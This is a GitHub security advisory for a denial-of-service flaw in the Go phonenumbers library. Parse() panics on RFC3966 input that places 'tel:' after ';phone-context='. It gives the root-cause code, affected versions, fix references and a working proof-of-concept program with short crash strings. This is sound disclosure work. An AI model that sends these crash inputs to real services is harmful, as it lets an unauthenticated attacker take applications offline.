---
id: "ghsa-374v-j3m9-frpm"
title: "GHSA-374v-j3m9-frpm: phonenumbers: Remote panic in Parse() via crafted RFC3966 input with `tel:` after `;phone-context=`"
aliases:
  - "GHSA-374v-j3m9-frpm"
  - "CVE-2026-81193"
order: 79738792
ghsa:
  id: "GHSA-374v-j3m9-frpm"
  severity: "HIGH"
  published: "2026-12-07T22:56:46Z"
  modified: "2026-12-07T22:56:47Z"
  ecosystems:
    - "Go"
  packages:
    - "github.com/nyaruka/phonenumbers"
    - "github.com/nyaruka/phonenumbers/v2"
  cwes:
    - "CWE-1286"
    - "CWE-248"
---

# GHSA-374v-j3m9-frpm: phonenumbers: Remote panic in Parse() via crafted RFC3966 input with \`tel:\` after \`;phone-context=\`

| Field | Value |
| --- | --- |
| Advisory | GHSA-374v-j3m9-frpm |
| Aliases | CVE-2026-81193 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-1286](https://cwe.mitre.org/data/definitions/1286.html), [CWE-248](https://cwe.mitre.org/data/definitions/248.html) |
| Published | 2026-12-07T22:56:46Z |
| Modified | 2026-12-07T22:56:47Z |
| Reviewed by GitHub | 2026-12-07T22:56:46Z |
| Published by NVD | 2026-12-07T19:17:46Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Go | github.com/nyaruka/phonenumbers | introduced 0, fixed 1.8.1 | \<= 1.8.0 |
| Go | github.com/nyaruka/phonenumbers/v2 | introduced 2.0.0, fixed 2.0.4 |  |

## Details

##### Summary
`phonenumbers.Parse()` panics with `slice bounds out of range` when given an RFC3966-style string in which the literal `tel:` appears *after* the `;phone-context=` parameter. `buildNationalNumberForParsing` locates the two markers with independent `strings.Index` calls and then slices `input[idx("tel:")+4 : idx(";phone-context=")]` without checking their relative order, so a start index greater than the end index crashes the goroutine. Because `Parse()` is the library's primary entry point for raw user-supplied strings, any handler that calls it on untrusted input without a `recover()` can be terminated by a single ~25-byte request.

##### Details
**Affected versions:** `<= v1.8.0` and `>= 2.0.0, < 2.0.4`

Root cause is in `phonenumberutil.go` (named `phonenumbers.go` prior to v1.8.0), function `buildNationalNumberForParsing`, lines 2839–2864 in v1.8.0:

```go
indexOfPhoneContext := strings.Index(numberToParse, RFC3966_PHONE_CONTEXT)

phoneContext := extractPhoneContext(numberToParse, indexOfPhoneContext)
if indexOfPhoneContext >= 0 && !isPhoneContextValid(phoneContext) {
    return ErrNotANumber
}
if indexOfPhoneContext > 0 {
    ...
    indexOfRfc3966Prefix := strings.Index(numberToParse, RFC3966_PREFIX)  // "tel:"
    indexOfNationalNumber := 0
    if indexOfRfc3966Prefix >= 0 {
        indexOfNationalNumber = indexOfRfc3966Prefix + len(RFC3966_PREFIX)
    }
    nationalNumber.WriteString(numberToParse[indexOfNationalNumber:indexOfPhoneContext])
}
```

Data flow for the input `"5;phone-context=+1;tel:x"`:

1. `indexOfPhoneContext = 1` (position of `;phone-context=`).
2. `extractPhoneContext` returns `"+1"` (the substring between `=` and the next `;`).
3. `isPhoneContextValid("+1")` returns `true` — `"+1"` matches `RFC3966_GLOBAL_NUMBER_DIGITS_PATTERN` — so the guard added for CVE-2025-10954 does **not** reject the input.
4. `indexOfPhoneContext > 0` is satisfied by the single leading byte.
5. `strings.Index(numberToParse, "tel:")` returns `19` (the `tel:` inside the trailing parameter), so `indexOfNationalNumber = 23`.
6. The slice expression evaluates to `numberToParse[23:1]`, and the Go runtime panics: `runtime error: slice bounds out of range [23:1]`.

The `isPhoneContextValid` check introduced in v1.2.2 (commit `0479e35`, CVE-2025-10954 / GHSA-fmjh-f678-cv3x) validates only the *value* of the `phone-context` parameter; it does not enforce that `tel:` — if present — precedes `;phone-context=`. Because trailing RFC3966 parameters after a valid `phone-context` are simply ignored by the validator, an attacker can smuggle `tel:` anywhere after the context and reach the unguarded slice.

The call chain from public API is `Parse` → `ParseToNumber` → `parseHelper` → `buildNationalNumberForParsing`. The input is well under `MAX_INPUT_STRING_LENGTH` (250), so the length pre-check in `parseHelper` does not help.

##### PoC
```
go mod init poc
go get github.com/nyaruka/phonenumbers@v1.8.0
go run .
```

```go
package main

import (
        "fmt"

        "github.com/nyaruka/phonenumbers"
)

func main() {
        inputs := []string{
                // "tel:" appears as a trailing parameter after a valid +NN phone-context.
                "5;phone-context=+1;tel:x",
                "5;phone-context=+49;foo=tel:",
        }
        for _, in := range inputs {
                func() {
                        defer func() {
                                if r := recover(); r != nil {
                                        fmt.Printf("[INPUT %q] PANIC in Parse(): %v\n", in, r)
                                }
                        }()
                        _, err := phonenumbers.Parse(in, "US")
                        fmt.Printf("[INPUT %q] no panic; err=%v\n", in, err)
                }()
        }
}
```

Expected output:

```
[INPUT "5;phone-context=+1;tel:x"] PANIC in Parse(): runtime error: slice bounds out of range [23:1]
[INPUT "5;phone-context=+49;foo=tel:"] PANIC in Parse(): runtime error: slice bounds out of range [28:1]
```

##### Impact
Any application that calls `phonenumbers.Parse()` (or `ParseAndKeepRawInput` / `ParseToNumber` / `IsNumberMatchWithOneRawInput`) on attacker-controlled string input is affected. A remote, unauthenticated attacker can send a single short string to crash the handling goroutine; if the call site is not wrapped in a `recover()` (e.g. a bare goroutine, gRPC handler without recovery interceptor, or CLI), the entire process terminates. This is a denial of service — no confidentiality or integrity impact. This issue is distinct from, and a bypass of, the fix for CVE-2025-10954, which addressed a different slice-bounds panic in the same function but did not add an ordering check between the `tel:` and `;phone-context=` markers.

## References

- WEB: <https://github.com/nyaruka/phonenumbers/security/advisories/GHSA-374v-j3m9-frpm>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-81193>
- WEB: <https://github.com/nyaruka/phonenumbers/pull/268>
- WEB: <https://github.com/nyaruka/phonenumbers/commit/be30c4cfc1ff5ff9b9213fadaee54e12a5e55a1c>
- WEB: <https://github.com/nyaruka/phonenumbers/commit/d8822927a23f06bbe0fd2fa786540452a08c2487>
- PACKAGE: <https://github.com/nyaruka/phonenumbers>
- WEB: <https://github.com/nyaruka/phonenumbers/releases/tag/v1.8.1>
- WEB: <https://github.com/nyaruka/phonenumbers/releases/tag/v2.0.4>
